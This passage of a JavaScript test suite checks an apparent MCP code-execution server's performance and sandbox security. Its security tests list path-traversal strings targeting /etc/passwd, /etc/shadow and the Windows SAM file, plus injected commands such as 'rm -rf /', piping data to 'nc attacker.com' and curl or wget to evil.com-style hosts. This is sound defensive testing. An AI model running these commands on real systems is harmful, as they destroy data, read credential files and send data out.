    const sessionId = randomUUID();
    const iterations = 10;
    const responseTimes = [];

    // Run multiple file operations to measure performance
    for (let i = 0; i < iterations; i++) {
      const start = performance.now();

      const response = await client.callTool('file_editor', {
        session_id: sessionId,
        operation: 'create',
        path: `perf_test_${i}.txt`,
        file_text: TestDataGenerator.sampleCode('javascript')
      });

      const end = performance.now();
      responseTimes.push(end - start);

      if (response.error) {
        throw new Error(`Performance test iteration ${i} failed`);
      }
    }

    const avgResponseTime = responseTimes.reduce((sum, time) => sum + time, 0) / iterations;
    const maxResponseTime = Math.max(...responseTimes);

    console.log(`    📊 Avg response time: ${Math.round(avgResponseTime)}ms, Max: ${Math.round(maxResponseTime)}ms`);

    if (avgResponseTime > TEST_CONFIG.performance_thresholds.response_time) {
      throw new Error(`Performance benchmark failed: ${Math.round(avgResponseTime)}ms > ${TEST_CONFIG.performance_thresholds.response_time}ms`);
    }
  });

  test('should handle multiple concurrent operations', async (client) => {
    const sessionId = randomUUID();
    const concurrentOperations = 10;
    const promises = [];

    const start = performance.now();

    // Launch concurrent file operations
    for (let i = 0; i < concurrentOperations; i++) {
      promises.push(
        client.callTool('file_editor', {
          session_id: sessionId,
          operation: 'create',
          path: `concurrent_perf_${i}.txt`,
          file_text: `Content for concurrent test ${i}\\n${TestDataGenerator.sampleCode('python')}`
        })
      );
    }

    const results = await Promise.all(promises);
    const end = performance.now();

    const totalTime = end - start;
    const avgTimePerOperation = totalTime / concurrentOperations;

    console.log(`    📊 ${concurrentOperations} concurrent operations completed in ${Math.round(totalTime)}ms (${Math.round(avgTimePerOperation)}ms avg)`);

    // Verify all operations succeeded
    for (let i = 0; i < results.length; i++) {
      if (results[i].error) {
        throw new Error(`Concurrent operation ${i} failed`);
      }
    }

    // Verify concurrency was more efficient than sequential
    const sequentialEstimate = concurrentOperations * TEST_CONFIG.performance_thresholds.response_time;
    if (totalTime > sequentialEstimate) {
      console.log(`    ⚠️  Concurrent performance warning: ${Math.round(totalTime)}ms > ${sequentialEstimate}ms estimated`);
    }
  });

  test('should handle large file operations efficiently', async (client) => {
    const sessionId = randomUUID();
    const largeContent = 'x'.repeat(1024 * 1024); // 1MB content
    const filename = 'large_file_test.txt';

    const start = performance.now();

    const createResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: largeContent
    });

    if (createResponse.error) {
      throw new Error(`Large file creation failed: ${createResponse.error.message}`);
    }

    const viewResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: filename
    });

    if (viewResponse.error) {
      throw new Error(`Large file viewing failed: ${viewResponse.error.message}`);
    }

    const end = performance.now();
    const totalTime = end - start;

    console.log(`    📊 1MB file operations completed in ${Math.round(totalTime)}ms`);

    if (totalTime > 5000) { // 5 second threshold for 1MB operations
      throw new Error(`Large file performance unacceptable: ${Math.round(totalTime)}ms`);
    }

    const viewResult = JSON.parse(viewResponse.result.content[0].text);
    if (viewResult.content.length !== largeContent.length) {
      throw new Error('Large file content corruption');
    }
  });
});

// Security Tests
framework.describe('🔒 Security and Validation Tests', ({ test }) => {
  test('should prevent directory traversal in file operations', async (client) => {
    const sessionId = randomUUID();
    const maliciousPaths = [
      '../../../etc/passwd',
      '..\\\\..\\\\..\\\\windows\\\\system32\\\\config\\\\sam',
      '/etc/shadow',
      'C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts',
      '....//....//etc/passwd'
    ];

    for (const maliciousPath of maliciousPaths) {
      const response = await client.callTool('file_editor', {
        session_id: sessionId,
        operation: 'view',
        path: maliciousPath
      });

      // Should either return an error or restrict to workspace
      if (!response.error) {
        const result = JSON.parse(response.result.content[0].text);
        if (result.metadata && result.metadata.absolutePath &&
            !result.metadata.absolutePath.includes('.code-execution/workspaces')) {
          throw new Error(`Path traversal vulnerability: ${maliciousPath} resolved to ${result.metadata.absolutePath}`);
        }
      }
    }
  });

  test('should sanitize command injection attempts', async (client) => {
    const sessionId = randomUUID();
    const maliciousCommands = [
      'echo "test"; rm -rf /',
      'echo "test" && cat /etc/passwd',
      'echo "test" | nc attacker.com 1337',
      'echo "test"; curl http://evil.com/steal',
      'echo "test" > /dev/null; wget http://bad.com/malware'
    ];

    for (const maliciousCommand of maliciousCommands) {
      const response = await client.callTool('bash_execution', {
        session_id: sessionId,
        command: maliciousCommand,
        timeout: 5000 // Short timeout for safety
      });

      if (response.error) {
        continue; // Command was blocked, which is good
      }

      const result = JSON.parse(response.result.content[0].text);

      // If command succeeded, check it was properly sandboxed
      if (result.return_code === 0) {
        // Verify output doesn't contain sensitive information
        if (result.stdout.includes('root:') || result.stdout.includes('password')) {
          throw new Error(`Command injection vulnerability: ${maliciousCommand}`);
        }
      }
    }
  });

  test('should validate file upload content', async (client) => {
    const sessionId = randomUUID();

    // Test various potentially malicious file contents
    const testCases = [
      { name: 'script.js', content: '<script>alert("xss")</script>', shouldReject: false },
      { name: 'test.json', content: '{"valid": "json"}', shouldReject: false },
      { name: 'invalid.json', content: '{"invalid": json}', shouldReject: true },
      { name: 'binary.exe', content: 'MZ\\x90\\x00', shouldReject: false }, // Binary content is allowed
    ];

    for (const testCase of testCases) {
      const response = await client.callTool('workspace_manager', {
        session_id: sessionId,
        operation: 'upload_file',
        file_path: testCase.name,
        content: testCase.content
      });

      const hasError = !!response.error;

      if (testCase.shouldReject && !hasError) {
        throw new Error(`Expected validation error for ${testCase.name}`);
      }

      if (!testCase.shouldReject && hasError) {
        throw new Error(`Unexpected validation error for ${testCase.name}: ${response.error.message}`);
      }
    }
  });

  test('should enforce session isolation', async (client) => {
    const session1 = randomUUID();
    const session2 = randomUUID();
    const sensitiveContent = 'SENSITIVE_DATA_SESSION_1';

    // Create file in session 1
    await client.callTool('file_editor', {
      session_id: session1,
      operation: 'create',
      path: 'sensitive.txt',
      file_text: sensitiveContent
    });

    // Try to access from session 2
    const response = await client.callTool('file_editor', {
      session_id: session2,
      operation: 'view',
      path: 'sensitive.txt'
    });

    if (!response.error) {
      const result = JSON.parse(response.result.content[0].text);
      if (result.content && result.content.includes(sensitiveContent)) {
        throw new Error('Session isolation vulnerability: Cross-session file access');
      }
    }

    // Verify file exists in original session
    const verifyResponse = await client.callTool('file_editor', {
      session_id: session1,
      operation: 'view',
      path: 'sensitive.txt'
    });

    if (verifyResponse.error) {
      throw new Error('File not accessible in original session');
    }
  });

  test('should limit resource usage per session', async (client) => {
    const sessionId = randomUUID();
    const resourceHeavyContent = 'x'.repeat(50 * 1024 * 1024); // 50MB

    const response = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'upload_file',
      file_path: 'large_file.txt',
      content: resourceHeavyContent,
      validate_size: true
    });

    if (!response.error) {
      throw new Error('Resource limit not enforced');
    }

    if (!response.error.message.includes('too large')) {
      throw new Error('Wrong error message for resource limit');
    }
  });

  test('should handle timeout protection', async (client) => {
    const sessionId = randomUUID();

    const response = await client.callTool('bash_execution', {
      session_id: sessionId,
      command: 'sleep 10',
      timeout: 2000 // 2 second timeout
    });

    const result = JSON.parse(response.result.content[0].text);

    if (result.return_code === 0) {
      throw new Error('Timeout protection not working');
    }

    if (!result.stderr.includes('timeout') && !result.error) {
      console.log(`    ℹ️  Command terminated with return code ${result.return_code} (timeout behavior)`);
    }
  });
});

// Run all tests
async function runTests() {
  const success = await framework.run();
  process.exit(success ? 0 : 1);
}

// Export for module usage
export { TestFramework, MCPTestClient, TestDataGenerator };

// Run if called directly
if (process.argv[1] === fileURLToPath(import.meta.url)) {
  runTests().catch((error) => {
    console.error(colorize('red', `Test runner error: ${error.message}`));
    process.exit(1);
  });
}
